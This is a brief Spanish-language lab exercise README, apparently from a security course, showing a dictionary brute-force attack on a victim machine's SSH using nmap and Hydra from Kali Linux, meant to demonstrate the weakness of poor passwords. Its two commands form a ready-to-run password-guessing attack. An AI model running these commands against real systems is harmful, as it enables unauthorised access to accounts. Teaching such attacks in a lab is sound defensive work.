# Práctica 15. Fuerza bruta con Hydra

Ataque de diccionario desde Kali Linux contra el SSH de una máquina víctima, para ver por qué las contraseñas débiles son un problema. Solo en laboratorio.

## Cómo correrlo

```
nmap IP_VICTIMA
hydra -L usuarios.txt -P passwords.txt ssh://IP_VICTIMA
```
